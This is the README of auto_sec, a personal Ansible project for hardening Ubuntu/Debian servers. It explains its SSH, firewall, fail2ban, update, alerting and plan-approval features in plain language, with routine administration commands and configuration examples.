```
 █████╗ ██╗   ██╗████████╗ ██████╗         ███████╗███████╗ ██████╗
██╔══██╗██║   ██║╚══██╔══╝██╔═══██╗        ██╔════╝██╔════╝██╔════╝
███████║██║   ██║   ██║   ██║   ██║        ███████╗█████╗  ██║
██╔══██║██║   ██║   ██║   ██║   ██║        ╚════██║██╔══╝  ██║
██║  ██║╚██████╔╝   ██║   ╚██████╔╝███████╗███████║███████╗╚██████╗
╚═╝  ╚═╝ ╚═════╝    ╚═╝    ╚═════╝ ╚══════╝╚══════╝╚══════╝ ╚═════╝
        server hardening - a personal research project
```

# auto_sec

![version](https://img.shields.io/badge/version-0.10.0-blue)
![status](https://img.shields.io/badge/status-personal%20research%20project-orange)
![license](https://img.shields.io/badge/license-MIT-green)

> **A personal research project.** auto_sec is one person's experiment in
> careful, explainable server hardening with Ansible. It is **not** a fully
> working or production service, and nothing here is certified or
> supported. Read what it does, try it on a throwaway server first, and
> see the [Disclaimer](#disclaimer).

**Version 0.10.0** · what's new and what's fixed: [CHANGELOG.md](CHANGELOG.md).

An Ansible playbook for an Ubuntu/Debian VPS. You describe each server in
one file, and every run shows a plan before it changes anything. What it
can do:

- SSH login rules **you choose** per server: keep them as they are, or
  keys only and no root password. Nothing gets stricter until your key
  works on a brand-new login, and an automatic undo timer covers every
  SSH change (see [SSH access](#ssh-access)).
- On a **new** server: turn the firewall (ufw) on with only the ports you
  list, install fail2ban and automatic security updates, and create the
  admin account. On an **existing** server it changes none of these
  unless you ask (see [Existing or new server](#existing-or-new-server)).
- Optional layers for a new server: Node/Docker + nginx + TLS, a local
  database, fwknop, and nightly client-side-encrypted backups (age) to a
  Backblaze B2 bucket whose key cannot delete.
- An opt-in daily **CVE watch** of your app's dependencies.
- Opt-in **login alerts**: a Telegram message when someone logs in (the
  console, SSH, su, sudo, Webmin), a daily "still alive" message, and a
  message when the alerts themselves stop (see
  [Login alerts](#login-alerts-role-08)).
- Opt-in **break-in alerts**: a Telegram message when a service starts a
  program it never started before, when something changes in the places
  intruders use to come back, and when a login looks around (see
  [Break-in alerts](#break-in-alerts-role-08)).
- Opt-in **buttons on the alerts**: end a login, stop a service or lock
  an SSH key from the Telegram message, with a second tap to confirm
  (see [Buttons (0.9)](#buttons-09)).
- A short report, written on your own computer, that states only what the
  run measured.

**Login alerts (0.7), break-in alerts (0.8) and the buttons (0.9) are
new and off by default.** They put nothing on your server until you set
`detection_enabled: true` (and `detection_breakin: true`,
`detection_buttons: true`). The detectors
of 0.1-0.5 (roles 08 and 09) did not work as documented: the ransomware
canary never alerted and the 5-minute audit scan worked only once
([issue #18](https://github.com/pythonistastic/auto_sec/issues/18)).
auto_sec no longer installs them, and warns if they are still on a
server. Login alerts and break-in alerts are the first two parts of a
rewrite. They only tell you. They do not stop a login or a program. With
the buttons you can do that yourself, from the message, after you have
seen it.

## Before you start (beginners)

You run this from a **control machine** — that can be your own computer,
or the server itself. Pick whichever is simpler for you:

### Option A — run it *on the server* (easiest, nothing to install locally)

You only need an SSH client to reach the server, which is already built
into Windows 10/11, macOS, and Linux. SSH into your VPS as root (your
provider emails you the IP and root password), then run the
[Quick start](#quick-start) commands right there:

```bash
ssh root@YOUR.SERVER.IP        # enter the root password when asked
```

The wizard runs in "local" mode and prints the one `ssh-keygen` command
to run on your laptop for future logins.

One limit: on the server itself, auto_sec cannot test a new login from
your laptop. So in local mode it never makes SSH logins stricter, and it
cannot turn ufw on (that also needs a fresh login test; the wizard writes
`firewall_state: keep`). To do either later, use Option B (see
[Local mode](#local-mode-running-on-the-server-itself)).

### Option B — run it *from your own computer* (to manage servers remotely)

This needs **git** and **Ansible**, which only run in a Unix-like
environment:

- **Windows:** install WSL (Windows Subsystem for Linux). In an
  Administrator PowerShell run `wsl --install`, reboot, and let it open
  Ubuntu. Do everything below *inside that Ubuntu window*.
- **macOS:** install [Homebrew](https://brew.sh), then `brew install git`.
- **Linux:** git is usually already present.

`./scripts/bootstrap.sh` installs Ansible for you on the first run, so
you don't have to install it by hand.

You do **not** need to prepare an SSH key in advance — the wizard makes
one for you if you don't have it (see "New to SSH keys?" below).

## Quick start

On your workstation (managing a remote server) **or** directly on the
server you want to harden:

```bash
git clone https://github.com/pythonistastic/auto_sec.git
cd auto_sec
./scripts/bootstrap.sh
```

The bootstrap installs Ansible and dependencies, then runs an
interactive wizard that:

1. asks whether the server is **existing** or **new**, then plain-language
   questions (admin account, ports, app, database, alerts, reboots,
   hostname and timezone),
2. generates every secret it can (age backup keypair, fwknop keys,
   database password),
3. writes `host_vars/<server>.yml` + `inventory/<server>.yml`
   (both gitignored), and
4. prints the exact commands: first the plan, then the run.

**Is the server already in use?** Choose `existing`. auto_sec then
changes only what you name, and you can ask for your OK before every run
that would change something. Start with the plan
(`-e autosec_plan_only=true`) and read it. Do not put the playbook in
cron.

**New to SSH keys?** You don't need to prepare anything first. An SSH key
is a pair — a **private** half that stays secret on your computer and a
**public** half that's safe to put on the server. When you run the wizard
from your workstation, it looks for an existing key and, if you don't
have one, offers to create it for you (and explains what it made). If
you're running the wizard *on the server itself*, it prints the exact
`ssh-keygen` command to run on your own laptop and asks you to paste the
public half. Either way it walks you through it — no prior knowledge
assumed.

**Supported targets:** Ubuntu 22.04 and 24.04. Debian 12 and 13 are
tested in CI only (see [Known limitations](#known-limitations)). The SSH
role needs a Debian-family system with OpenSSH 8.2 or newer; anywhere
else, set `ssh_hardening_enabled: false`.

## Existing or new server

Every server needs one line in its `host_vars`. It has no default: the
run stops until you set it.

```yaml
autosec_server: existing   # or: new
```

- **`existing`**: a server that already runs something. auto_sec changes
  **nothing unless you ask for it by name**. It does not turn ufw on,
  install fail2ban or automatic updates, or create an account. It runs no
  ufw command on a ufw that is already on.
- **`new`**: a brand-new server with nothing on it yet. auto_sec turns
  ufw on (SSH plus the ports in `firewall_inbound`), installs fail2ban
  and automatic security updates, and creates the admin account
  `deploy_user` with passwordless sudo (when it is also `ssh_admin_user`).

Each of these has its own setting, and the `existing`/`new` line only
picks its default. You can always write the value yourself:

| Setting | `existing` | `new` | Values |
|---|---|---|---|
| `deploy_user_account` | `keep` | `create` (when `deploy_user` is `ssh_admin_user`) | `keep`, `create` |
| `unattended_upgrades_enabled` | `keep` | `auto` | `auto`, `true`, `keep` |
| `fail2ban_hardening_enabled` | `keep` | `true` | `keep`, `true` |
| `firewall_state` | `keep` | `enabled` | `keep`, `enabled` |
| `cve_watch_enabled` | `false` | `false` | `true`, `false` |
| `detection_enabled` | `false` | `false` | `true`, `false` |
| `detection_breakin` | `false` | `false` | `true`, `false` |

What auto_sec never does by itself, on either kind of server: changing
an existing account, writing kernel settings, running a ufw command on
an active ufw, restarting services through needrestart, touching a PAM
file, or installing login alerts or break-in alerts.

## The plan, and your OK

Every run starts with checks that only read, and then prints a plan:
one line per role, the totals, and a plan id. Nothing changes before
that point. A run on a server where nothing would change looks like
this:

```
auto_sec 0.6.0 plan for canary (autosec_server: existing)
  01 base:      no change
  02 ssh:       no change
  03 firewall:  ufw active, kept (no ufw command); fail2ban: keep (no install, no file, no reload)
  04-07:        skipped (not configured)
  08 detection: off (detection_enabled: false)
  09 watcher:   not managed (no change)
  10 report:    writes reports/security-report-canary.md on this computer; nothing on the server
  11 cve:       skipped (cve_watch_enabled: false)
  12 cage:      skipped (cage_enabled: false)
  packages:     nothing to install
  server: 0 files, 0 packages, 0 services (re)started, 0 firewall rules
  Plan id: 1a2b3c4d5e6f  (no server change: approval not needed)
```

- `-e autosec_plan_only=true` prints the plan and stops. This is the
  safest first command on any server.
- `autosec_require_approval: true` (in `host_vars`) makes a run that
  would change the server stop at the plan. Run it again with
  `-e autosec_approve=<plan id>`. If what the run would change is
  different (another file content, package or rule), the plan id is
  different too, and the run stops again. Notes are not part of the id.
  A run that changes nothing needs no OK, and neither does `--check`.
- A run over several hosts without `-l` stops before it connects
  anywhere (an empty `-l ""` counts as no `-l`), unless you confirm the
  count with `-e autosec_confirm_hosts=<n>`. Hosts run one at a time,
  and the first failure stops the rest.

## Declarative / CI use (without the wizard)

You can skip the wizard and drive auto_sec from committed config — write
`host_vars/<server>.yml` and `inventory/<server>.yml` yourself, then run
`ansible-playbook`. This suits CI, fleets, and GitOps.

The playbook **fails fast**: the `pre_tasks` of [site.yml](site.yml)
check every required variable, and every role's read-only checks run
there too, *before* any change. An incomplete or unsafe config stops the
run instead of leaving a half-done server.

If your checkout is under `/mnt/c` (WSL), Ansible ignores an
`ansible.cfg` there. Set `ANSIBLE_INVENTORY_UNPARSED_FAILED=1` in your
shell, so a broken inventory file stops the run instead of being skipped.

Minimal `host_vars` by scope (only what each needs):

```yaml
# Required on every server:
autosec_server: existing               # or new
# SSH login choices (required, no default). Always quote "no".
ssh_admin_user: "root"                 # set ansible_user to the same name
ssh_admin_public_keys: ["ssh-ed25519 AAAA... you@host"]
ssh_permit_root_login: keep            # keep | prohibit-password | "no"
ssh_password_authentication: keep      # keep | "no"
autosec_require_approval: true         # recommended on a server in use

# A new server with a web app: open 80 and 443 when ufw is turned on.
firewall_inbound:
  - { port: 80 }
  - { port: 443 }

# Add an app + TLS (enables role 05; a new web server only):
app_type: "node"                 # or docker
client_domain: "app.example.com" # required with app_type
letsencrypt_email: "ops@example.com"   # required with app_type (real address)

# Add a database (enables role 06; a new database server only):
db_engine: "postgres"            # or mysql
db_name: "appdb"
db_user: "appuser"
db_password: "..."               # use ansible-vault

# Add backups (enables role 07):
b2_bucket: "my-backups"
b2_key_id: "..."
b2_app_key: "..."                # use ansible-vault
age_public_key: "age1..."

# Alerts (login alerts, break-in alerts, backup status, CVE watch):
telegram_bot_token: "..."
telegram_chat_id: "..."

# Login alerts (role 08; needs the two lines above):
detection_enabled: true
detection_quiet_ssh_keys:          # the key auto_sec's own runs log in with
  - { fingerprint: "SHA256:...", label: "ci" }

# Break-in alerts (role 08; needs detection_enabled: true):
detection_breakin: true

# Buttons on the alerts (role 08; needs detection_enabled: true, and a
# Telegram bot that no other server with buttons uses):
detection_buttons: true
detection_buttons_users: [111111111]   # your Telegram account's number

# The cage for a web app (role 12): an account of its own and a short
# list of what the app may start and write. See "The cage for a web app".
cage_enabled: true
cage_sites:
  - name: shop
    dir: /srv/shop
    node: /usr/bin/node
    start: [node_modules/next/dist/bin/next, start, -H, 127.0.0.1, -p, "3000"]
    writable: [.next/cache, .next/server/route-cache]
    secrets: [.env.local]
    mode: report                       # the try-out; later: refuse
```

Optional roles (04 fwknop, 05 app, 06 database, 07 backups) are loaded
**only when their trigger var is set** (`paranoia_level: high`,
`app_type`, `db_engine`, `b2_bucket`). They set up something new, so
each stops when the server already has that service or one of its files
and it is not auto_sec's (nginx, an `app` login account or `app_dir`, a
database cluster, root's `rclone.conf`, `/opt/backup` files). Everything
else defaults in [group_vars/all.yml](group_vars/all.yml), and
[host_vars/example-client.yml](host_vars/example-client.yml) shows a new
and an existing server.

## SSH access

This section explains what auto_sec does to SSH, and what you choose.

### What auto_sec changes, and what it leaves alone

- It writes one file: `/etc/ssh/sshd_config.d/00-autosec.conf`. It
  never rewrites the main `/etc/ssh/sshd_config` or other drop-in files,
  so your provider's settings keep working.
- It writes only what you chose. A setting left as `keep` is not
  written at all.
- It only **adds** SSH keys. It never deletes or rewrites a key line.
  You remove old keys yourself.
- It never moves the SSH port, and never touches `ssh.socket`.

### The login model

You choose these per server in `host_vars/<server>.yml`. The wizard
asks.

| Variable | Values | Meaning |
|---|---|---|
| `ssh_admin_user` | an account, default `deploy` | The account you **and** Ansible log in as. Its keys (`ssh_admin_public_keys`) are added and tested. If it is not root, it must exist, or `deploy_user_account: create` must create it. |
| `ssh_permit_root_login` | `keep`, `prohibit-password`, `"no"` | Root login over SSH. `prohibit-password` means keys only. `"no"` needs a non-root admin account. |
| `ssh_password_authentication` | `keep`, `"no"` | Password login, for every account. `"no"` means keys only. |

- The two login choices have **no default**. The run stops until you
  set both.
- auto_sec never writes `yes`.
- Always quote `"no"`. Unquoted, YAML reads it as `false`, and the run
  stops with "quote it".
- Set `ansible_user` in the inventory to the same name as
  `ssh_admin_user`. A stricter rule is applied only on a run where
  Ansible really is logged in as that account. Otherwise it waits, and
  the run tells you why.

Optional extras, all off by default: `ssh_allow_users` (an AllowUsers
list; it must contain the admin account) and `ssh_extra_settings` (a
fixed list of sshd settings, such as `MaxAuthTries`). The old
`ssh_max_auth_tries` is gone: use `ssh_extra_settings.MaxAuthTries`.

### Two stages: keep first, tighten later

**Stage 1** changes nothing about how you log in:

```yaml
ssh_admin_user: root            # or deploy
ssh_admin_public_keys:
  - "ssh-ed25519 AAAA... you@laptop"
ssh_permit_root_login: keep
ssh_password_authentication: keep
```

Run it. Then check, from a **new** terminal, that your key works
(exit code 0 means yes):

```bash
ssh -o BatchMode=yes -o PreferredAuthentications=publickey \
    -i ~/.ssh/your_key root@your.server.ip true
```

**Stage 2**, later, one server at a time. First move every tool that
logs in with a password to a key: VS Code Remote-SSH, scripts,
teammates. Then set:

```yaml
ssh_permit_root_login: prohibit-password
ssh_password_authentication: "no"
```

Look at the plan first (`-e autosec_plan_only=true --tags ssh`), then run
for real. Only these two settings change.

While root login or password login is still on, every run prints a
warning, "SSH login NOT hardened", and the report says so too. In
stage 1 that is expected.

### What a run does to SSH

1. **Checks before anything changes.** They run before role 01, and in
   `--check` too. They only read. The run stops if:
   - `ssh_port` is not the port sshd listens on, or Ansible did not
     arrive on it;
   - a port change is waiting in the files but is not live yet (the
     hidden `ssh.socket` switch);
   - the SSH files changed after sshd last loaded them;
   - an earlier undo is still pending;
   - the run would change sshd, and ufw is active but no rule lets a
     new SSH connection reach `ssh_port` (the login tests would fail);
   - the command line has `-e ansible_ssh_args` or `-e ansible_become`
     (they would replace the login tests' own options).
2. **A trial run on a copy.** The new config is built in
   `/run/auto-sec` and checked with `sshd -t`. The run shows the
   before and after (`sshd -T`). If a login setting you did not choose
   would change, it stops.
3. **Keys are added**, then tested on a **brand-new** connection, the
   way Ansible logs in. If a rule gets stricter and the test fails,
   nothing is written.
4. **An undo timer is armed.** The default is 5 minutes
   (`ssh_revert_seconds`). The run prints the exact server time.
5. The file is written, checked, and **loaded at once** with
   `systemctl try-reload-or-restart ssh.service`. Open sessions
   normally stay connected.
6. **A second fresh login test.** Only when it works is the undo
   cancelled.

If something fails in between, the old files come back and sshd is
reloaded. If the connection drops, the timer does it at the deadline.
If the server reboots inside the window, a boot-time unit puts the old
files back before sshd starts.

While the timer is armed, do not reboot and do not edit `/etc/ssh`.
Check it with `sudo auto-sec-ssh-guard status`.

One more safety rule: for the length of the run, your IP is added to
fail2ban's ignore list (remote mode, when fail2ban's `sshd` jail is
active), so a failed test cannot get you banned. It is removed at the
end. The plan mentions it as a runtime-only note.

### Local mode (running on the server itself)

In local mode, auto_sec cannot test a new login from your laptop. So it
only applies SSH settings that change nothing, and it cannot turn ufw
on. If your choice would change a login rule, or turn ufw on, the run
stops before any change, and tells you to run it from your own computer.
Use `keep` (and `firewall_state: keep`) in local mode. Tighten later,
from your computer.

An SSH login from the server to itself (`ansible_host: 127.0.0.1`)
counts as local mode too: its login tests use a key stored on the
server, so they prove nothing about your own computer.

### The SSH port

`ssh_port` must be the port sshd **already** listens on (default 22).
auto_sec checks it, but never moves sshd. To move the port, follow
[docs/ssh-port.md](docs/ssh-port.md).

### High mode keeps SSH visible

With `paranoia_level: high`, auto_sec installs and starts fwknop (on a
server without fwknop of your own), but the SSH port **stays visible**
and rate-limited, as in standard mode. Hiding SSH behind a knock returns
in a later release. High mode needs `fwknop_pcap_intf`, the network
interface fwknopd listens on (for example `eth0`).

A high-mode server set up by auto_sec 0.1–0.3 has **no** ufw rule for
SSH (0.3's fwknop role deleted it). Before you run auto_sec there, knock,
log in, and add it: `sudo ufw limit <ssh_port>/tcp`. Otherwise the
run refuses, because its login tests need new connections. auto_sec
does not add rules to an active ufw. See CHANGELOG "Upgrading".

### Connecting

```bash
ssh -i /path/to/your_private_key <admin account>@your.server.ip
```

The private key stays on your machine. The server only holds the
public key. If you used the wizard, later runs are just:

```bash
ansible-playbook -i inventory site.yml -l <server>
```

**Don't lock yourself out.** Keep a break-glass path until you have
confirmed access:

- set `office_static_ip` to your office or home static IP (never the
  server's own). auto_sec uses it only where it writes:
  - with `fail2ban_hardening_enabled: true` (the default with `new`) it
    goes into `ignoreip` of auto_sec's fail2ban file, so fail2ban does
    not ban it (`fail2ban_ignore_ips` adds more fixed IPs; if your own
    `jail.local` sets `ignoreip`, that list replaces auto_sec's, and the
    run warns when your IP is then missing);
  - when auto_sec turns ufw on, it adds a rule above the others that lets
    this address reach SSH without the rate limit.
  With `keep` (the default with `existing`) and on a ufw that is already
  on, auto_sec adds it nowhere: put it in your own `jail.local` and ufw
  rules;
- keep your provider's console/VNC (e.g. Contabo) reachable.

### Upgrading a server set up by 0.1–0.3

Old versions replaced the main `sshd_config` with a file that has no
`Include` line. auto_sec refuses that file until you migrate it once. In
short: set the login choices that match what you want (the
[CHANGELOG](CHANGELOG.md) has a block that matches 0.3), then run once:

```bash
ansible-playbook -i inventory site.yml -l <server> --tags ssh \
  -e ssh_migrate_sshd_config=true
```

The stock `sshd_config` comes back, under the same trial run and undo
timer. Keys that 0.1–0.3 deleted cannot be recovered.

## The admin account and sudo

Role 01 creates an account only when you ask for it:
`deploy_user_account: create` (the default with `autosec_server: new`
when `deploy_user` is also `ssh_admin_user`).

- It creates `deploy_user` if it is missing: a home folder, shell
  `/bin/bash`, password locked (key login only), and **no extra groups**.
  (0.1–0.5 also added it to `sudo`.)
- It gives the account passwordless sudo in its own file,
  `/etc/sudoers.d/<deploy_user>`, checked with `visudo` first. Line 1
  says the file is auto_sec's.
- It never changes an account that already exists: not its shell,
  groups, home or password.
- It stops before any change if that sudo file is yours, if your sudo
  rules already name the account or one of its groups (sudo uses the
  last rule that matches, so a new rule could override yours), or if
  `/etc/sudoers` does not read `/etc/sudoers.d`.
- If `ssh_admin_user` does not exist and this run would not create it,
  the run stops before anything changes.

With `keep` (the default with `existing`), auto_sec creates no account
and writes no sudo rule.

## Root's password and your hosting provider

On many cloud servers, the provider's panel sets root's password
through cloud-init: when the server is made, and again at every password
reset in the panel. The provider's systems then hold that password.
Whoever gets into those systems can log in as root on the server's
console. No firewall, fail2ban or SSH setting covers the console.

Every run checks for this, on `existing` and `new` servers alike. The
check only reads:

- From root's line in `/etc/shadow` it takes two things: is there a
  password, and the day it was last changed. The hash never leaves the
  server.
- From cloud-init it takes the days on which cloud-init set a password
  for root. Two kinds of days count:
  - a day on which cloud-init's log says it set root's password;
  - a day on which cloud-init's mark under `/var/lib/cloud` shows that
    its password step ran, and its log does not say whose password was
    set (the log of that run is rotated away or gone).

  A day on which the step ran and the log names no root does not count:
  a server made with keys only, a server made from your own image, a
  step that is set to run at every boot.

If root's password was not changed on a later day than the last day
that counts, the plan shows note `N01-R1` and the report has the same
text:

```
[N01-R1] root's password was set by cloud-init on 2026-05-11 (cloud-init's
log names root), and it was not changed on a later day. [...] The hosting
provider's panel can set root's password through cloud-init, so the
provider's systems may hold this password. Change it inside the server
with `passwd`. A reset in the panel hands the new password to the provider
again.
```

- **What to do:** log in and run `passwd`. Do not use the panel's reset.
- Where root can also log in over SSH with a password, the note says so.
- The password file keeps days, not times. If you changed the password
  later on the same day, the note still shows.
- With no day that counts, there is no note, and the report says "not
  checked". The check does not see a password that a provider set in
  some other way.
- **An empty password** gets its own note, `N01-R2`. With the default
  settings of Ubuntu and Debian, anyone at the server's console, and any
  account on the server with `su`, can then become root without a
  password. Set one with `passwd`.
- auto_sec **never changes or locks root's password.** The provider's
  console is the way back in after a lockout, and it needs an account
  with a password.

## Updates, reboots, hostname and timezone

Role 01 handles automatic security updates (`unattended-upgrades`).

### What auto_sec changes, and what it leaves alone

- It writes at most one apt file,
  `/etc/apt/apt.conf.d/51autosec-unattended-upgrades`, and only for a
  setting you chose (reboots, origins, excluded packages, or
  `unattended_upgrades_enabled: true`). With the defaults it writes no
  apt file at all. It never edits the distro's `20auto-upgrades` or
  `50unattended-upgrades`. One exception, only when you ask for it: on
  a server set up by auto_sec 0.1–0.4, see
  **Upgrading from 0.1–0.4** below.
- Your own settings go in a file that sorts after auto_sec's, for
  example `52unattended-upgrades-local`. Yours win. If yours would
  cancel a choice you made for auto_sec, the run stops and names your
  file and line.
- With `auto` (the default with `new`) it installs `unattended-upgrades`
  if it is missing. The package's own setup turns the updates on (the
  Debian and Ubuntu default). auto_sec writes no update switch of its
  own, so the distro's way to turn them off
  (`dpkg-reconfigure unattended-upgrades`) keeps working, and an interval
  of yours (for example weekly) stays. If the updates are off, or the
  package was removed, they stay off and the run warns. `true` turns them
  on with auto_sec's own file and keeps them on. `keep` (the default with
  `existing`) leaves them as they are and installs nothing; an auto_sec
  file from an earlier `true` run stays too. If another `unattended_*`
  value would rewrite that file without its update switches, the run
  stops (R01-U1) and asks you for `true` or `auto`.
- It never turns on automatic reboots unless you choose them.
- It leaves the hostname and the timezone alone unless you set them.
- It writes no kernel settings. The lines 0.1–0.5 put in
  `/etc/sysctl.conf` stay; they are yours now. On Debian 13, where that
  file is no longer read at boot, the run tells you.
- It no longer upgrades every package on every run. On a brand-new
  server, add `-e apt_full_upgrade=true` to the first run.

Before anything changes, a read-only check (also in `--check`) runs apt
itself on a copy of the configuration with auto_sec's file added, and
shows which update settings would change.

| Variable | Default | Values |
|---|---|---|
| `unattended_upgrades_enabled` | `keep` (`existing`), `auto` (`new`) | `auto`, `true` or `keep`. auto_sec never turns updates off. |
| `unattended_automatic_reboot` | `keep` | `keep`, `true` or `false` |
| `unattended_reboot_time` | none | `"HH:MM"`, quoted. Required with `true`. |
| `unattended_origins` | `keep` | `keep` or `security` |
| `unattended_exclude_docker` | `false` | `true`: Docker is never updated automatically |
| `unattended_upgrade_blacklist` | `[]` | exact package names, never updated automatically |
| `server_hostname` | `keep` | `keep` or a hostname |
| `timezone` | `keep` | `keep` or a name such as `"UTC"` |
| `apt_full_upgrade` | `false` | one run only, with `-e` |
| `apt_migrate_unattended_upgrades` | `false` | one run only, with `-e` (0.1–0.4 servers) |

To allow reboots at a time you choose:

```yaml
unattended_automatic_reboot: true
unattended_reboot_time: "03:30"   # quoted; in the server's own timezone
```

Updates run at about 06:00–07:00 server time. A reboot time that has
already passed that day means the next day.

A Docker update restarts the Docker service and every container. With
`unattended_exclude_docker: true`, Docker is never updated
automatically, and you update it yourself.

A hostname change is refused while a mail server listens on port 25,
465 or 587. A timezone change first lists the cron jobs and timers it
moves.

### Package installs

Every package auto_sec installs goes through one shared check
(`roles/autosec-apt`). It installs only what a feature you chose needs,
without recommended packages:

- apt first does a dry run, and the run stops before any change if the
  install would upgrade or remove a package you have;
- the run stops if systemd has unit edits it has not loaded yet (a
  package's install script would load them);
- needrestart is held back during auto_sec's installs, so it does not
  restart your services. It runs at your next apt run, as before.

With `existing` and nothing else chosen, auto_sec installs nothing.

### Upgrading from 0.1–0.4

auto_sec 0.1–0.4 replaced `50unattended-upgrades` with its own file,
which turns on automatic reboots at 04:00 (and on Debian matched no
archive, so nothing was updated). When that file is still exactly
0.1–0.4's, the run stops and shows what putting the distro's file back
changes. Then run once with:

```bash
ansible-playbook -i inventory site.yml -l <server> --tags base \
  -e apt_migrate_unattended_upgrades=true
```

The old file is kept in `/var/lib/auto-sec/backup/`. On Debian the
next nightly run may then install many waiting updates (point releases
too) and restart services; set `unattended_origins: security` first to
allow security updates only. To keep the old file as your own instead,
add a comment line to it.

## Firewall (ufw)

- **auto_sec runs no ufw command on a ufw that is already on.** It does
  not add, change, reorder or restart anything there. If one of your
  `firewall_inbound` ports is missing, the run prints the `sudo ufw ...`
  line for you to run.
- It turns ufw on only when ufw is off (or not installed) **and**
  `firewall_state: enabled` (the default with `new`). Incoming traffic
  is then denied, except SSH (`firewall_ssh_rule`, rate-limited by
  default), your break-glass address and the ports in `firewall_inbound`.
  80 and 443 are no longer opened by default: list them.
- Before turning ufw on, it checks that:
  - every port that listens now is let in, or listed in
    `firewall_closed_ok`;
  - the server does not forward traffic (VPN, Docker, routing), and no
    other firewall tool is in charge;
  - ufw's own kernel settings would not weaken yours;
  - SSH stays open, and ufw would still be on after a reboot.
- Then it turns ufw on under an automatic undo and tests a brand-new SSH
  login. If that login fails, ufw goes back off and its files are put
  back.
- `egress_lockdown: true` denies outgoing traffic except DNS, NTP, HTTP
  and HTTPS (plus `egress_allow_extra`), only when this run turns ufw on.
  `false` leaves the outgoing policy as it is.

```yaml
firewall_state: enabled          # turn an inactive ufw on
firewall_inbound:
  - { port: 443 }                         # tcp from anywhere
  - { port: 51820, proto: udp }
  - { port: 5432, from: "203.0.113.0/24" } # one address or network
firewall_closed_ok: ["3000/tcp"]          # listens now, may close
```

## fail2ban

- With `fail2ban_hardening_enabled: keep` (the default with `existing`),
  auto_sec leaves fail2ban alone: no install, no file, no reload. If an
  earlier run left its `00-autosec.conf`, the run tells you.
- With `true` (the default with `new`), auto_sec installs fail2ban if it
  is missing (it then starts and bans; the plan says what it bans and who
  is exempt) and writes one file: `/etc/fail2ban/jail.d/00-autosec.conf`.
  It never writes `jail.local`.
- fail2ban reads that file first, right after `jail.conf`. So every
  value that your own files set wins (`jail.local`, other `jail.d`
  files).
- auto_sec's values are fail2ban `[DEFAULT]` values
  (`fail2ban_defaults`), plus `enabled` and `port` for the `sshd` jail.
  `fail2ban_defaults: {}` sets no values at all.
- Before anything changes, fail2ban's own config reader runs on a copy
  of `/etc/fail2ban` (also in `--check`). The run shows what would
  change, and stops if auto_sec's values would change a jail of yours
  (for example a `recidive` jail without its own `maxretry`), or if
  your config does not load.
- fail2ban is reloaded only when its effective config changes. A reload
  keeps the bans. When nothing changes, there is no reload.
- Role 03 adds no nginx jails. Role 05 (only when `app_type` is set)
  adds `nginx-http-auth` and `nginx-botsearch` in
  `/etc/fail2ban/jail.d/00-autosec-nginx.conf` after it has installed
  nginx, with the same checks (`fail2ban_nginx_jails: false` turns them
  off). A server whose nginx is yours gets none.
- A `jail.local` written by auto_sec 0.1–0.4 is refused. The run shows
  what migrating it changes. Then run once with
  `-e fail2ban_migrate_jail_local=true`: the file moves to
  `/var/lib/auto-sec/fail2ban/`. To keep it as your own file instead,
  add a comment line to it. The migration also stops if a jail would
  stop ignoring an address that the old file's `ignoreip` line holds
  (add it to `fail2ban_ignore_ips` first).

### Slow scanners (opt-in)

A slow scanner tries one SSH password every few minutes. The `sshd` jail
counts failures in a short window (auto_sec's default: 4 in 10 minutes),
so it never reaches the limit. `fail2ban_slow_scanners: true` adds three
things. It is off on every server, `existing` or `new`, and it also works
with `fail2ban_hardening_enabled: keep` when fail2ban is installed.

- **`sshd-slow`**: the same failed logins, counted over a day. 6 in 1 day
  ban for 1 week (`fail2ban_slow_sshd`). It reads what your `sshd` jail
  reads and bans with the same tool.
- **`recidive`**: an address the other jails ban 3 times in 1 week is
  banned for 4 weeks, on all ports (`fail2ban_slow_recidive`). It is for
  addresses the `sshd` jail and your other jails ban again and again.
  `sshd-slow` alone cannot reach it, because it bans an address at most
  once a week; its ban counts as one of the three. It is left out when
  you have a `recidive` jail of your own, when fail2ban does not log to
  a file, or when its ban would use another firewall tool than the
  `sshd` jail. The run says which. `fail2ban_slow_recidive_enabled:
  false` leaves it out by choice.
- **A longer memory** (`dbpurgeage`). By default fail2ban forgets an
  address about a day after a short ban, so ban times that should grow
  start over. auto_sec sets at least `fail2ban_slow_dbpurgeage` (30
  days), more when a jail bans or looks back for longer, and never less
  than the server has.

auto_sec writes two files of its own:
`/etc/fail2ban/jail.d/00-autosec-slow.conf` and
`/etc/fail2ban/fail2ban.d/00-autosec.conf`. Your `jail.local`,
`fail2ban.local` and jails are not changed, and fail2ban is reloaded, not
restarted. After the reload the run checks that every other jail has the
values and the bans it had, and that fail2ban's process is the same.

- **Name your own addresses first** (`office_static_ip`,
  `fail2ban_ignore_ips`). A ban now lasts a week, and 6 mistyped
  passwords in a day are enough. The new jails ignore what your `sshd`
  jail ignores, plus these addresses. The run warns when the computer
  you run it from is not exempt.
- **The first reload looks back a day.** `sshd-slow` counts the failed
  logins of the last day when it starts, so it can ban many addresses at
  once.
- **What it cannot catch:** a scan spread over many addresses, with one
  or two tries from each. Every address stays under the limit.
- With `bantime.increment` on (auto_sec's `fail2ban_defaults` turn it
  on), a repeat ban is longer each time, and it comes after fewer failed
  logins. Without a `bantime.maxtime` there is no limit; auto_sec sets
  none, and the run says so.
- `bantime: -1` bans until you unban
  (`sudo fail2ban-client unban <address>`).
- The run stops, before it changes anything, when a jail or section
  named `sshd-slow` is yours, when another jail would change, or when
  fail2ban is not installed.
- `false` later removes nothing. The run names the two files and the
  commands to remove them.

## The layers

| # | Role | Purpose |
|---|------|---------|
| 00 | plan | The plan, the plan id and your OK (no server access) |
| 01 | base | Automatic security updates (reboots only if you choose), hostname, timezone, the admin account only with `create` |
| 02 | ssh-hardening | Login rules you choose, key tested first, automatic undo |
| 03 | firewall | ufw turned on only when off and chosen; fail2ban (its own `jail.d` file; your `jail.local` wins) |
| 04 | fwknop | Single Packet Authorization (SSH stays visible) |
| 05 | app-runtime | Node/PM2 or Docker + hardened nginx + TLS (a new web server only) |
| 06 | database | Localhost only, least privilege (a new database server only) |
| 07 | backups | Encrypted nightly backups to a no-delete B2 bucket |
| 08 | detection | Opt-in login alerts (Telegram), with a daily "still alive" message; opt-in break-in alerts; opt-in buttons on the alerts; warns about 0.1–0.5's audit rules |
| 09 | watcher | Changes nothing: warns about 0.1–0.5's detectors (#18) |
| 10 | report | A short report on your own computer |
| 11 | cve-watch | Opt-in daily dependency + OS CVE scan against OSV.dev |
| 12 | app-cage | Opt-in: a web app runs as an account of its own, with systemd's limits and a short list of what it may start and write |

`roles/autosec-apt` is the shared package check.

